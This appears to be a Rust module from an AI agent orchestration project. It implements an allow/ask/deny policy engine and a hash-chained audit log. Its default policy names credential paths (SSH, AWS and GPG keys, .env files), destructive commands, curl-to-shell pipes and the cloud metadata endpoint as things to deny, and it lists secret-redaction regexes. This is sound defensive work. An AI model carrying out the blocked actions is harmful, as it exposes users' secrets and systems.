// SPDX-License-Identifier: Apache-2.0
//! AI Orchestra 2.0 — Shield policy evaluation and tamper-evident audit log.
//!
//! Shield is a deterministic, fail-closed authorization gate for tool actions
//! (file access, shell commands, network requests, desktop control, MCP tool
//! calls). It evaluates declarative allow/ask/deny rules in policy order using
//! first-match-wins precedence (the built-in policy lists deny rules first,
//! then narrow allows, then catch-all `ask` rules), and can append each
//! decision to a SHA-256 hash-chained JSONL audit log.
//!
//! Honest scope: this module is an authorization *decision* layer. It does not
//! sandbox processes by itself, and pattern matching on shell command text is
//! not a defense against obfuscated commands. Actual OS isolation is a
//! separate control (see `scripts/sandbox.sh` / `windows_sandbox.py`).
#![allow(dead_code)]

use super::*;
use fs2::FileExt;
use std::collections::HashMap;
use std::io::Write;

const POLICY_VERSION: u64 = 1;
const MAX_POLICY_BYTES: usize = 1024 * 1024;
const MAX_POLICY_RULES: usize = 4096;
const MAX_POLICY_FIELD_CHARS: usize = 1024;
/// Maximum characters of free-text detail stored in an audit entry.
pub const MAX_AUDIT_DETAIL_CHARS: usize = 400;

#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum Effect {
    Allow,
    Ask,
    Deny,
}

impl Effect {
    pub fn parse(s: &str) -> Option<Self> {
        match s.trim().to_ascii_lowercase().as_str() {
            "allow" => Some(Self::Allow),
            "ask" => Some(Self::Ask),
            "deny" => Some(Self::Deny),
            _ => None,
        }
    }

    pub fn as_str(self) -> &'static str {
        match self {
            Self::Allow => "allow",
            Self::Ask => "ask",
            Self::Deny => "deny",
        }
    }
}

#[derive(Clone, Debug)]
pub struct Rule {
    pub id: String,
    pub action: String,
    pub resource: String,
    pub effect: Effect,
    pub reason: Option<String>,
}

impl Rule {
    pub fn to_json(&self) -> Value {
        json!({
            "id": self.id,
            "action": self.action,
            "resource": self.resource,
            "effect": self.effect.as_str(),
            "reason": self.reason,
        })
    }
}

#[derive(Clone, Debug)]
pub struct Policy {
    pub version: u64,
    pub default_effect: Effect,
    pub rules: Vec<Rule>,
}

impl Policy {
    /// Built-in conservative policy. Rules are ordered: credential-like paths
    /// and destructive commands are denied first, then narrow allows, then
    /// catch-all `ask` rules, with `default_effect: deny` for unknown actions.
    /// Because evaluation is first-match-wins, a custom policy must keep deny
    /// rules ahead of any broader allow rules.
    pub fn default_policy() -> Self {
        let rule = |id: &str, action: &str, resource: &str, effect: Effect, reason: &str| Rule {
            id: id.into(),
            action: action.into(),
            resource: resource.into(),
            effect,
            reason: Some(reason.into()),
        };
        use Effect::{Allow, Ask, Deny};
        let rules = vec![
            // Credential-like paths are always denied, even inside a workspace.
            rule(
                "deny-ssh-keys",
                "fs.*",
                "**/.ssh/**",
                Deny,
                "SSH key material is protected",
            ),
            rule(
                "deny-aws-credentials",
                "fs.*",
                "**/.aws/**",
                Deny,
                "cloud credential files are protected",
            ),
            rule(
                "deny-gnupg",
                "fs.*",
                "**/.gnupg/**",
                Deny,
                "GPG key material is protected",
            ),
            rule(
                "deny-env-file",
                "fs.*",
                "**/.env",
                Deny,
                "dotenv secrets are protected",
            ),
            rule(
                "deny-env-variants",
                "fs.*",
                "**/.env.*",
                Deny,
                "dotenv variants are protected (including .env.example)",
            ),
            rule(
                "deny-private-keys",
                "fs.*",
                "**/*.pem",
                Deny,
                "PEM key/certificate material is protected",
            ),
            rule(
                "deny-key-files",
                "fs.*",
                "**/*.key",
                Deny,
                "key files are protected",
            ),
            rule(
                "deny-id-rsa",
                "fs.*",
                "**/id_rsa*",
                Deny,
                "private identity keys are protected",
            ),
            rule(
                "deny-git-metadata-write",
                "fs.write",
                "**/.git/**",
                Deny,
                "Git metadata must not be rewritten by agents",
            ),
            // Read rules.
            rule(
                "allow-workspace-read",
                "fs.read",
                "workspace/**",
                Allow,
                "workspace read is allowed",
            ),
            rule(
                "allow-temp-read",
                "fs.read",
                "temp/**",
                Allow,
                "scratch directory read is allowed",
            ),
            rule(
                "ask-other-read",
                "fs.read",
                "**",
                Ask,
                "reads outside workspace/temp require approval",
            ),
            // Write rules.
            rule(
                "allow-workspace-write",
                "fs.write",
                "workspace/**",
                Allow,
                "workspace write is allowed",
            ),
            rule(
                "allow-temp-write",
                "fs.write",
                "temp/**",
                Allow,
                "scratch directory write is allowed",
            ),
            rule(
                "ask-other-write",
                "fs.write",
                "**",
                Ask,
                "writes outside workspace/temp require approval",
            ),
            // Shell rules (matched against whitespace-collapsed, lowercased command text).
            rule(
                "deny-rm-root-recursive",
                "shell.exec",
                "rm -rf*",
                Deny,
                "recursive force delete is denied",
            ),
            rule(
                "deny-rm-fr-recursive",
                "shell.exec",
                "rm -fr*",
                Deny,
                "recursive force delete is denied",
            ),
            rule(
                "deny-windows-format",
                "shell.exec",
                "format *",
                Deny,
                "disk format is denied",
            ),
            rule(
                "deny-shutdown",
                "shell.exec",
                "shutdown*",
                Deny,
                "host shutdown is denied",
            ),
            rule(
                "deny-device-write",
                "shell.exec",
                "dd if=* of=/dev/*",
                Deny,
                "raw device writes are denied",
            ),
            rule(
                "deny-curl-pipe-shell",
                "shell.exec",
                "*curl*|*sh",
                Deny,
                "piping downloads into a shell is denied",
            ),
            rule(
                "deny-curl-pipe-bash",
                "shell.exec",
                "*curl*|*bash",
                Deny,
                "piping downloads into a shell is denied",
            ),
            rule(
                "allow-git-status",
                "shell.exec",
                "git status*",
                Allow,
                "read-only git status",
            ),
            rule(
                "allow-git-diff",
                "shell.exec",
                "git diff*",
                Allow,
                "read-only git diff",
            ),
            rule(
                "allow-cargo-test",
                "shell.exec",
                "cargo test*",
                Allow,
                "bounded local test run",
            ),
            rule(
                "allow-cargo-check",
                "shell.exec",
                "cargo check*",
                Allow,
                "bounded local compile check",
            ),
            rule(
                "ask-other-shell",
                "shell.exec",
                "*",
                Ask,
                "shell commands require approval by default",
            ),
            // Network rules.
            rule(
                "deny-cloud-metadata-ip",
                "net.request",
                "*://169.254.169.254*",
                Deny,
                "cloud instance metadata endpoint is denied",
            ),
            rule(
                "deny-cloud-metadata-host",
                "net.request",
                "*metadata.google.internal*",
                Deny,
                "cloud instance metadata endpoint is denied",
            ),
            rule(
                "allow-loopback-ipv4",
                "net.request",
                "http://127.0.0.1*",
                Allow,
                "loopback HTTP is allowed",
            ),
            rule(
                "allow-loopback-localhost",
                "net.request",
                "http://localhost*",
                Allow,
                "loopback HTTP is allowed",
            ),
            rule(
                "allow-loopback-ipv6",
                "net.request",
                "http://[::1]*",
                Allow,
                "loopback HTTP is allowed",
            ),
            rule(
                "ask-other-network",
                "net.request",
                "*",
                Ask,
                "non-loopback or non-HTTP network requests require approval",
            ),
            // Computer-use / MCP actions default to ask.
            rule(
                "ask-desktop-control",
                "desktop.control",
                "*",
                Ask,
                "desktop control requires approval",
            ),
            rule(
                "ask-mcp-tools",
                "mcp.tool",
                "*",
                Ask,
                "MCP tool invocation requires approval",
            ),
        ];
        Self {
            version: POLICY_VERSION,
            default_effect: Deny,
            rules,
        }
    }

    pub fn from_json(v: &Value) -> std::result::Result<Self, String> {
        let version = v
            .get("version")
            .and_then(Value::as_u64)
            .ok_or_else(|| "policy requires numeric 'version'".to_string())?;
        if version != POLICY_VERSION {
            return Err(format!(
                "unsupported policy version {version}; expected {POLICY_VERSION}"
            ));
        }
        let default_effect = v
            .get("default_effect")
            .and_then(Value::as_str)
            .and_then(Effect::parse)
            .ok_or_else(|| "policy 'default_effect' must be allow, ask, or deny".to_string())?;
        let raw_rules = v
            .get("rules")
            .and_then(Value::as_array)
            .ok_or_else(|| "policy requires a 'rules' array".to_string())?;
        if raw_rules.len() > MAX_POLICY_RULES {
            return Err(format!(
                "policy has {} rules; limit is {MAX_POLICY_RULES}",
                raw_rules.len()
            ));
        }
        let valid_action_pattern = |s: &str| {
            !s.is_empty()
                && s.chars().all(|c| {
                    c.is_ascii_lowercase()
                        || c.is_ascii_digit()
                        || matches!(c, '.' | '_' | '-' | '*' | '?')
                })
        };
        let mut rules = Vec::with_capacity(raw_rules.len());
        let mut seen = std::collections::HashSet::new();
        for (idx, r) in raw_rules.iter().enumerate() {
            let obj = r
                .as_object()
                .ok_or_else(|| format!("rule #{idx} must be a JSON object"))?;
            for key in obj.keys() {
                if !matches!(
                    key.as_str(),
                    "id" | "action" | "resource" | "effect" | "reason"
                ) {
                    return Err(format!("rule #{idx} has unknown key '{key}'"));
                }
            }
            let id = r
                .get("id")
                .and_then(Value::as_str)
                .map(str::trim)
                .filter(|s| !s.is_empty())
                .ok_or_else(|| format!("rule #{idx} requires a non-empty 'id'"))?
                .to_string();
            if !seen.insert(id.clone()) {
                return Err(format!("duplicate rule id '{id}'"));
            }
            let action = r
                .get("action")
                .and_then(Value::as_str)
                .map(|s| s.trim().to_ascii_lowercase())
                .filter(|s| !s.is_empty())
                .ok_or_else(|| format!("rule '{id}' requires a non-empty 'action'"))?;
            if !valid_action_pattern(&action) {
                return Err(format!("rule '{id}' has invalid action pattern '{action}'"));
            }
            let resource = r
                .get("resource")
                .and_then(Value::as_str)
                .map(str::trim)
                .filter(|s| !s.is_empty())
                .ok_or_else(|| format!("rule '{id}' requires a non-empty 'resource'"))?
                .to_string();
            if resource.len() > MAX_POLICY_FIELD_CHARS {
                return Err(format!("rule '{id}' resource pattern is too long"));
            }
            if resource.chars().any(|c| c == '\0' || c.is_control()) {
                return Err(format!(
                    "rule '{id}' resource pattern contains control characters"
                ));
            }
            let effect_s = r
                .get("effect")
                .and_then(Value::as_str)
                .ok_or_else(|| format!("rule '{id}' requires 'effect'"))?;
            let effect = Effect::parse(effect_s)
                .ok_or_else(|| format!("rule '{id}' has invalid effect '{effect_s}'"))?;
            let reason = r.get("reason").and_then(Value::as_str).map(str::to_string);
            if let Some(reason) = &reason {
                if reason.len() > MAX_POLICY_FIELD_CHARS
                    || reason.chars().any(|c| c == '\0' || c.is_control())
                {
                    return Err(format!(
                        "rule '{id}' reason is too long or contains control characters"
                    ));
                }
            }
            rules.push(Rule {
                id,
                action,
                resource,
                effect,
                reason,
            });
        }
        Ok(Self {
            version,
            default_effect,
            rules,
        })
    }

    pub fn load(path: &Path) -> std::result::Result<Self, String> {
        let meta = fs::metadata(path)
            .map_err(|e| format!("cannot stat policy {}: {e}", path.display()))?;
        if meta.len() > MAX_POLICY_BYTES as u64 {
            return Err(format!(
                "policy {} is {} bytes; limit is {MAX_POLICY_BYTES}",
                path.display(),
                meta.len()
            ));
        }
        let raw = fs::read_to_string(path)
            .map_err(|e| format!("cannot read policy {}: {e}", path.display()))?;
        let v: Value = serde_json::from_str(&raw)
            .map_err(|e| format!("policy {} is not valid JSON: {e}", path.display()))?;
        Self::from_json(&v)
    }

    /// Stable SHA-256 fingerprint of the policy content (for approval binding).
    pub fn hash(&self) -> String {
        sha256_hex(&self.to_json().to_string())
    }

    pub fn to_json(&self) -> Value {
        json!({
            "version": self.version,
            "default_effect": self.default_effect.as_str(),
            "rules": self.rules.iter().map(Rule::to_json).collect::<Vec<_>>(),
        })
    }
}

fn is_broad_action_wildcard(pat: &str) -> bool {
    matches!(pat, "*" | "*.*" | "**")
}

fn action_pattern_covers(earlier: &str, later: &str) -> bool {
    if earlier == later || is_broad_action_wildcard(earlier) {
        return true;
    }
    if let Some(prefix) = earlier.strip_suffix(".*") {
        return later == prefix || later.starts_with(&format!("{prefix}."));
    }
    if let Some(prefix) = earlier.strip_suffix('*') {
        return later.starts_with(prefix);
    }
    false
}

fn is_broad_resource_wildcard(pat: &str) -> bool {
    matches!(pat, "*" | "**" | "**/*" | "/**")
}

fn resource_pattern_covers(earlier: &str, later: &str) -> bool {
    if earlier.eq_ignore_ascii_case(later) || is_broad_resource_wildcard(earlier) {
        return true;
    }
    if let Some(prefix) = earlier.strip_suffix('*') {
        return !prefix.is_empty()
            && later
                .to_ascii_lowercase()
                .starts_with(&prefix.to_ascii_lowercase());
    }
    false
}

/// Lint a Shield policy for rule-ordering hazards under first-match-wins semantics:
/// - `shadowed_allow`: an earlier `deny`/`ask` rule completely covers a later `allow` rule.
/// - `unreachable_rule`: an earlier rule with identical/broader patterns makes a later rule dead.
/// - `catch_all_before_specific`: a broad wildcard rule appears before more specific rules.
pub fn lint_policy(policy: &Policy) -> Value {
    let mut findings: Vec<Value> = Vec::new();
    for (j, later) in policy.rules.iter().enumerate() {
        for (i, earlier) in policy.rules[..j].iter().enumerate() {
            let act_cov = action_pattern_covers(&earlier.action, &later.action);
            let res_cov = resource_pattern_covers(&earlier.resource, &later.resource);
            if act_cov && res_cov {
                let kind = if matches!(earlier.effect, Effect::Deny | Effect::Ask)
                    && later.effect == Effect::Allow
                {
                    "shadowed_allow"
                } else {
                    "unreachable_rule"
                };
                findings.push(json!({
                    "kind": kind,
                    "severity": if kind == "shadowed_allow" { "error" } else { "warning" },
                    "earlier_index": i,
                    "earlier_id": earlier.id,
                    "earlier_effect": earlier.effect.as_str(),
                    "later_index": j,
                    "later_id": later.id,
                    "later_effect": later.effect.as_str(),
                    "message": format!(
                        "rule '{}' ({}) at index {} covers rule '{}' ({}) at index {}",
                        earlier.id, earlier.effect.as_str(), i,
                        later.id, later.effect.as_str(), j
                    )
                }));
                break;
            }
        }
        if is_broad_action_wildcard(&later.action)
            && is_broad_resource_wildcard(&later.resource)
            && j + 1 < policy.rules.len()
        {
            findings.push(json!({
                "kind": "catch_all_before_specific",
                "severity": "error",
                "rule_index": j,
                "rule_id": later.id,
                "message": format!(
                    "catch-all rule '{}' at index {} appears before {} later rule(s)",
                    later.id, j, policy.rules.len() - j - 1
                )
            }));
        }
    }
    let error_count = findings
        .iter()
        .filter(|f| f["severity"].as_str() == Some("error"))
        .count();
    let warning_count = findings
        .iter()
        .filter(|f| f["severity"].as_str() == Some("warning"))
        .count();
    json!({
        "valid": error_count == 0,
        "policy_version": policy.version,
        "rule_count": policy.rules.len(),
        "default_effect": policy.default_effect.as_str(),
        "error_count": error_count,
        "warning_count": warning_count,
        "findings": findings,
    })
}

#[derive(Clone, Debug)]
pub struct Decision {
    pub action: String,
    pub resource: String,
    pub effect: Effect,
    pub rule_id: Option<String>,
    pub reason: String,
    pub matched_rules: Vec<(String, Effect)>,
    pub policy_version: u64,
}

impl Decision {
    pub fn to_json(&self) -> Value {
        json!({
            "action": self.action,
            "resource": self.resource,
            "effect": self.effect.as_str(),
            "allowed": self.effect == Effect::Allow,
            "requires_approval": self.effect == Effect::Ask,
            "rule_id": self.rule_id,
            "reason": self.reason,
            "matched_rules": self.matched_rules.iter().map(|(id, e)| json!({"id": id, "effect": e.as_str()})).collect::<Vec<_>>(),
            "policy_version": self.policy_version,
        })
    }
}

fn normalize_action(raw: &str) -> std::result::Result<String, String> {
    let action = raw.trim().to_ascii_lowercase();
    if action.is_empty() {
        return Err("action must not be empty".into());
    }
    if !action
        .chars()
        .all(|c| c.is_ascii_alphanumeric() || matches!(c, '.' | '_' | '-'))
    {
        return Err(format!(
            "invalid action '{action}': use lowercase letters, digits, '.', '_' or '-'"
        ));
    }
    Ok(action)
}

/// Normalize a filesystem path lexically for policy matching.
///
/// Handles Windows device prefixes (`\\\\?\\`, `\\\\.\\`, `//?/`, `//./`),
/// UNC paths, mixed separators, `.`/`..`, and per-segment Windows quirks
/// (trailing dots/spaces are stripped and NTFS alternate-data-stream suffixes
/// are removed before matching, mirroring how Windows resolves names).
/// This is a lexical normalization only; it does not resolve symlinks or
/// junctions (the exec runner resolves the executable separately).
fn normalize_path(raw: &str) -> String {
    let mut replaced = raw.replace('\\', "/");
    // Windows verbatim/device prefixes.
    let lower = replaced.to_ascii_lowercase();
    if lower.starts_with("//?/unc/") {
        replaced = format!("//{}", &replaced[8..]);
    } else if lower.starts_with("//?/") || lower.starts_with("//./") {
        replaced = replaced[4..].to_string();
    }
    let (prefix, rest) = if let Some(r) = replaced.strip_prefix("//") {
        ("//".to_string(), r)
    } else if replaced.starts_with('/') {
        ("/".to_string(), replaced.trim_start_matches('/'))
    } else {
        let bytes = replaced.as_bytes();
        if bytes.len() >= 2 && bytes[0].is_ascii_alphabetic() && bytes[1] == b':' {
            let drive = format!("{}:", (bytes[0] as char).to_ascii_lowercase());
            (drive, replaced[2..].trim_start_matches('/'))
        } else {
            (String::new(), replaced.as_str())
        }
    };
    let mut stack: Vec<String> = Vec::new();
    for seg in rest.split('/') {
        match seg {
            "" | "." => {}
            ".." => {
                stack.pop();
            }
            other => {
                let mut cleaned = other.to_string();
                // NTFS alternate data stream: `name:stream` resolves to `name`.
                // Applied to relative paths too because Windows accepts ADS on
                // relative paths; erring toward the shorter name is stricter.
                if let Some(pos) = cleaned.find(':') {
                    cleaned.truncate(pos);
                }
                // Windows strips trailing dots and spaces from path segments.
                let trimmed = cleaned.trim_end_matches([' ', '.']);
                if trimmed.is_empty() {
                    continue;
                }
                cleaned = trimmed.to_string();
                stack.push(cleaned);
            }
        }
    }
    let joined = stack.join("/");
    match prefix.as_str() {
        "" => {
            if joined.is_empty() {
                ".".into()
            } else {
                joined
            }
        }
        "/" => format!("/{joined}"),
        "//" => format!("//{joined}"),
        drive => {
            if joined.is_empty() {
                format!("{drive}/")
            } else {
                format!("{drive}/{joined}")
            }
        }
    }
}

fn normalize_url(raw: &str) -> String {
    if let Some(pos) = raw.find("://") {
        let scheme = raw[..pos].to_ascii_lowercase();
        let rest = &raw[pos + 3..];
        let (authority, path) = match rest.find('/') {
            Some(i) => (&rest[..i], &rest[i..]),
            None => (rest, ""),
        };
        format!(
            "{}://{}{}",
            scheme,
            authority.to_ascii_lowercase(),
            path.trim_end_matches('/')
        )
    } else {
        raw.trim_end_matches('/').to_string()
    }
}

fn normalize_resource(action: &str, raw: &str) -> std::result::Result<String, String> {
    let trimmed = raw.trim();
    if trimmed.is_empty() {
        return Err("resource must not be empty".into());
    }
    if trimmed.contains('\0') {
        return Err("resource must not contain NUL bytes".into());
    }
    if action.starts_with("fs.") {
        return Ok(normalize_path(trimmed));
    }
    if action == "shell.exec" {
        return Ok(trimmed
            .split_whitespace()
            .collect::<Vec<_>>()
            .join(" ")
            .to_lowercase());
    }
    if action == "net.request" {
        return Ok(normalize_url(trimmed));
    }
    Ok(trimmed.to_string())
}

fn glob_segment_match(pattern: &str, text: &str) -> bool {
    let p: Vec<char> = pattern.chars().collect();
    let t: Vec<char> = text.chars().collect();
    let (mut pi, mut ti) = (0usize, 0usize);
    let (mut star, mut mark) = (None::<usize>, 0usize);
    while ti < t.len() {
        if pi < p.len() && (p[pi] == '?' || p[pi] == t[ti]) {
            pi += 1;
            ti += 1;
        } else if pi < p.len() && p[pi] == '*' {
            star = Some(pi);
            pi += 1;
            mark = ti;
        } else if let Some(s) = star {
            pi = s + 1;
            mark += 1;
            ti = mark;
        } else {
            return false;
        }
    }
    while pi < p.len() && p[pi] == '*' {
        pi += 1;
    }
    pi == p.len()
}

fn glob_match(pattern: &str, text: &str) -> bool {
    glob_segment_match(pattern, text)
}

fn path_segments_match(p: &[&str], t: &[&str]) -> bool {
    fn go(
        p: &[&str],
        t: &[&str],
        i: usize,
        j: usize,
        memo: &mut HashMap<(usize, usize), bool>,
    ) -> bool {
        if let Some(&r) = memo.get(&(i, j)) {
            return r;
        }
        let r = if i == p.len() {
            j == t.len()
        } else if p[i] == "**" {
            go(p, t, i + 1, j, memo) || (j < t.len() && go(p, t, i, j + 1, memo))
        } else if j < t.len() && glob_segment_match(p[i], t[j]) {
            go(p, t, i + 1, j + 1, memo)
        } else {
            false
        };
        memo.insert((i, j), r);
        r
    }
    go(p, t, 0, 0, &mut HashMap::new())
}

fn resource_matches(action: &str, pattern: &str, resource: &str) -> bool {
    if action.starts_with("fs.") {
        // Filesystem matching is case-insensitive (Windows/macOS semantics) so
        // `WORKSPACE/.SSH/ID_RSA` cannot dodge a deny rule on case-sensitive
        // comparison. The normalized resource string keeps its original case.
        let p_owned: Vec<String> = pattern.split('/').map(str::to_ascii_lowercase).collect();
        let t_owned: Vec<String> = resource.split('/').map(str::to_ascii_lowercase).collect();
        let p: Vec<&str> = p_owned.iter().map(String::as_str).collect();
        let t: Vec<&str> = t_owned.iter().map(String::as_str).collect();
        path_segments_match(&p, &t)
    } else {
        glob_match(pattern, resource)
    }
}

fn action_matches(pattern: &str, action: &str) -> bool {
    glob_match(pattern, action)
}

pub fn evaluate(
    policy: &Policy,
    action: &str,
    resource: &str,
) -> std::result::Result<Decision, String> {
    let action_n = normalize_action(action)?;
    let resource_n = normalize_resource(&action_n, resource)?;
    let mut matched: Vec<(String, Effect, Option<String>)> = Vec::new();
    for rule in &policy.rules {
        let action_pattern = rule.action.to_ascii_lowercase();
        if action_matches(&action_pattern, &action_n)
            && resource_matches(&action_n, &rule.resource, &resource_n)
        {
            matched.push((rule.id.clone(), rule.effect, rule.reason.clone()));
        }
    }
    // First-match-wins: ordered rules are the precedence model, so deny rules
    // must be listed before broader allow/ask rules.
    let (effect, rule_id, reason) = match matched.first() {
        Some((id, e, reason)) => (
            *e,
            Some(id.clone()),
            reason
                .clone()
                .unwrap_or_else(|| format!("matched rule '{id}'")),
        ),
        None => (
            policy.default_effect,
            None,
            "no rule matched; policy default applies".to_string(),
        ),
    };
    Ok(Decision {
        action: action_n,
        resource: resource_n,
        effect,
        rule_id,
        reason,
        matched_rules: matched.into_iter().map(|(id, e, _)| (id, e)).collect(),
        policy_version: policy.version,
    })
}

#[derive(Clone, Debug)]
pub struct AuditEntry {
    pub seq: u64,
    pub ts_unix: u64,
    pub actor: String,
    pub action: String,
    pub resource: String,
    pub effect: Effect,
    pub rule_id: Option<String>,
    pub policy_version: u64,
    /// Optional lifecycle event (`exec-start`, `exec-result`, `approval`).
    /// Omitted from the JSON and hash for plain decision entries so audit logs
    /// written by earlier builds still verify unchanged.
    pub event: Option<String>,
    /// Optional outcome (`allowed`, `denied`, `success`, `failed`, ...).
    pub outcome: Option<String>,
    /// Optional bounded, redacted free-text detail. Never contains raw child
    /// stdout/stderr or secrets.
    pub detail: Option<String>,
    pub prev_hash: String,
    pub hash: String,
}

pub fn sha256_hex(input: &str) -> String {
    let mut hasher = Sha256::new();
    hasher.update(input.as_bytes());
    let digest = hasher.finalize();
    digest.iter().map(|b| format!("{b:02x}")).collect()
}

/// Redact common secret shapes from text before it is written to an audit
/// log or returned in execution summaries. Best-effort defense in depth: it
/// cannot catch every secret format, so callers must also avoid putting
/// secrets in resource strings, arguments and environment variables.
pub fn redact_sensitive(raw: &str) -> String {
    let mut out = raw.to_string();
    let patterns: &[(&str, &str)] = &[
        (
            r"(?i)\b(bearer\s+)[A-Za-z0-9._~+/\-]{8,}=*",
            "${1}[REDACTED]",
        ),
        (r"(?i)\b(basic\s+)[A-Za-z0-9+/]{8,}=*", "${1}[REDACTED]"),
        (
            r"(?i)\b(password|passwd|pwd|secret|token|api[_-]?key|access[_-]?key|authorization)(\s*[=:]\s*)\S+",
            "${1}${2}[REDACTED]",
        ),
        (
            r"\b(ghp_|gho_|ghu_|ghs_|ghr_|github_pat_)[A-Za-z0-9_]{8,}",
            "[REDACTED]",
        ),
        (r"\bsk-[A-Za-z0-9_\-]{8,}", "[REDACTED]"),
        (r"\bAKIA[0-9A-Z]{12,}", "[REDACTED]"),
        (r"\bya29\.[0-9A-Za-z_\-]{8,}", "[REDACTED]"),
        (
            r"(?i)(-----BEGIN [A-Z ]*PRIVATE KEY-----)[\s\S]*",
            "${1}[REDACTED]",
        ),
    ];
    for (pat, rep) in patterns {
        if let Ok(re) = regex::Regex::new(pat) {
            out = re.replace_all(&out, *rep).into_owned();
        }
    }
    out
}

fn bounded_redacted(s: &str, max_chars: usize) -> String {
    let redacted = redact_sensitive(s);
    let trimmed = redacted.trim();
    if trimmed.chars().count() <= max_chars {
        trimmed.to_string()
    } else {
        format!("{}...", trimmed.chars().take(max_chars).collect::<String>())
    }
}

/// Hash the audit entry fields (excluding `hash` itself). Optional lifecycle
/// fields are included only when present, preserving hashes of older entries.
fn audit_hash(entry: &AuditEntry) -> String {
    let mut payload = json!({
        "seq": entry.seq,
        "ts_unix": entry.ts_unix,
        "actor": entry.actor,
        "action": entry.action,
        "resource": entry.resource,
        "effect": entry.effect.as_str(),
        "rule_id": entry.rule_id,
        "policy_version": entry.policy_version,
        "prev_hash": entry.prev_hash,
    });
    if let Some(obj) = payload.as_object_mut() {
        if let Some(event) = &entry.event {
            obj.insert("event".into(), json!(event));
        }
        if let Some(outcome) = &entry.outcome {
            obj.insert("outcome".into(), json!(outcome));
        }
        if let Some(detail) = &entry.detail {
            obj.insert("detail".into(), json!(detail));
        }
    }
    sha256_hex(&payload.to_string())
}

impl AuditEntry {
    pub fn to_json(&self) -> Value {
        let mut v = json!({
            "seq": self.seq,
            "ts_unix": self.ts_unix,
            "actor": self.actor,
            "action": self.action,
            "resource": self.resource,
            "effect": self.effect.as_str(),
            "rule_id": self.rule_id,
            "policy_version": self.policy_version,
            "prev_hash": self.prev_hash,
            "hash": self.hash,
        });
        if let (Some(obj), Some(event)) = (v.as_object_mut(), &self.event) {
            obj.insert("event".into(), json!(event));
        }
        if let (Some(obj), Some(outcome)) = (v.as_object_mut(), &self.outcome) {
            obj.insert("outcome".into(), json!(outcome));
        }
        if let (Some(obj), Some(detail)) = (v.as_object_mut(), &self.detail) {
            obj.insert("detail".into(), json!(detail));
        }
        v
    }
}

fn parse_audit_line(line: &str) -> std::result::Result<AuditEntry, String> {
    let v: Value = serde_json::from_str(line).map_err(|e| format!("invalid audit JSON: {e}"))?;
    let seq = v.get("seq").and_then(Value::as_u64).ok_or("missing seq")?;
    let ts_unix = v
        .get("ts_unix")
        .and_then(Value::as_u64)
        .ok_or("missing ts_unix")?;
    let actor = v
        .get("actor")
        .and_then(Value::as_str)
        .ok_or("missing actor")?
        .to_string();
    let action = v
        .get("action")
        .and_then(Value::as_str)
        .ok_or("missing action")?
        .to_string();
    let resource = v
        .get("resource")
        .and_then(Value::as_str)
        .ok_or("missing resource")?
        .to_string();
    let effect = v
        .get("effect")
        .and_then(Value::as_str)
        .and_then(Effect::parse)
        .ok_or("missing or invalid effect")?;
    let rule_id = v.get("rule_id").and_then(Value::as_str).map(str::to_string);
    let policy_version = v
        .get("policy_version")
        .and_then(Value::as_u64)
        .ok_or("missing policy_version")?;
    let prev_hash = v
        .get("prev_hash")
        .and_then(Value::as_str)
        .ok_or("missing prev_hash")?
        .to_string();
    let hash = v
        .get("hash")
        .and_then(Value::as_str)
        .ok_or("missing hash")?
        .to_string();
    let event = v.get("event").and_then(Value::as_str).map(str::to_string);
    let outcome = v.get("outcome").and_then(Value::as_str).map(str::to_string);
    let detail = v.get("detail").and_then(Value::as_str).map(str::to_string);
    Ok(AuditEntry {
        seq,
        ts_unix,
        actor,
        action,
        resource,
        effect,
        rule_id,
        policy_version,
        event,
        outcome,
        detail,
        prev_hash,
        hash,
    })
}

/// Append a decision to a hash-chained JSONL audit log.
///
/// The file is locked exclusively for the whole read-last-entry + append
/// sequence so concurrent writers on the same host produce one linear chain.
/// Actor and resource are redacted before writing.
pub fn append_audit(
    path: &Path,
    actor: &str,
    decision: &Decision,
) -> std::result::Result<AuditEntry, String> {
    append_entry(path, actor, decision, None, None, None)
}

/// Append a decision plus optional lifecycle event/outcome/detail.
pub fn append_event(
    path: &Path,
    actor: &str,
    decision: &Decision,
    event: &str,
    outcome: &str,
    detail: Option<&str>,
) -> std::result::Result<AuditEntry, String> {
    append_entry(path, actor, decision, Some(event), Some(outcome), detail)
}

fn append_entry(
    path: &Path,
    actor: &str,
    decision: &Decision,
    event: Option<&str>,
    outcome: Option<&str>,
    detail: Option<&str>,
) -> std::result::Result<AuditEntry, String> {
    let actor_clean = bounded_redacted(actor, 120);
    if actor_clean.is_empty() {
        return Err("audit actor must not be empty".into());
    }
    if let Some(parent) = path.parent() {
        if !parent.as_os_str().is_empty() {
            fs::create_dir_all(parent)
                .map_err(|e| format!("cannot create audit directory: {e}"))?;
        }
    }
    let mut file = fs::OpenOptions::new()
        .create(true)
        .read(true)
        .append(true)
        .open(path)
        .map_err(|e| format!("cannot open audit log {}: {e}", path.display()))?;
    file.lock_exclusive()
        .map_err(|e| format!("cannot lock audit log: {e}"))?;
    let result = (|| -> std::result::Result<AuditEntry, String> {
        let mut existing = String::new();
        use std::io::{Read as _, Seek as _, SeekFrom};
        file.seek(SeekFrom::Start(0))
            .map_err(|e| format!("cannot seek audit log: {e}"))?;
        file.read_to_string(&mut existing)
            .map_err(|e| format!("cannot read audit log: {e}"))?;
        let mut prev_hash = "0".repeat(64);
        let mut prev_seq = 0u64;
        for line in existing.lines().filter(|l| !l.trim().is_empty()) {
            let entry = parse_audit_line(line)
                .map_err(|e| format!("existing audit log is corrupt: {e}"))?;
            prev_hash = entry.hash;
            prev_seq = entry.seq;
        }
        let ts_unix = SystemTime::now()
            .duration_since(UNIX_EPOCH)
            .map(|d| d.as_secs())
            .unwrap_or(0);
        let mut entry = AuditEntry {
            seq: prev_seq + 1,
            ts_unix,
            actor: actor_clean,
            action: bounded_redacted(&decision.action, 80),
            resource: bounded_redacted(&decision.resource, 600),
            effect: decision.effect,
            rule_id: decision.rule_id.clone(),
            policy_version: decision.policy_version,
            event: event.map(|s| bounded_redacted(s, 60)),
            outcome: outcome.map(|s| bounded_redacted(s, 60)),
            detail: detail.map(|s| bounded_redacted(s, MAX_AUDIT_DETAIL_CHARS)),
            prev_hash,
            hash: String::new(),
        };
        entry.hash = audit_hash(&entry);
        let line = format!("{}\n", entry.to_json());
        file.write_all(line.as_bytes())
            .map_err(|e| format!("cannot write audit log: {e}"))?;
        let _ = file.sync_all();
        Ok(entry)
    })();
    let _ = FileExt::unlock(&file);
    result
}

/// Verify the audit log hash chain from the first entry to the last.
pub fn verify_audit(path: &Path) -> std::result::Result<Value, String> {
    let raw = fs::read_to_string(path)
        .map_err(|e| format!("cannot read audit log {}: {e}", path.display()))?;
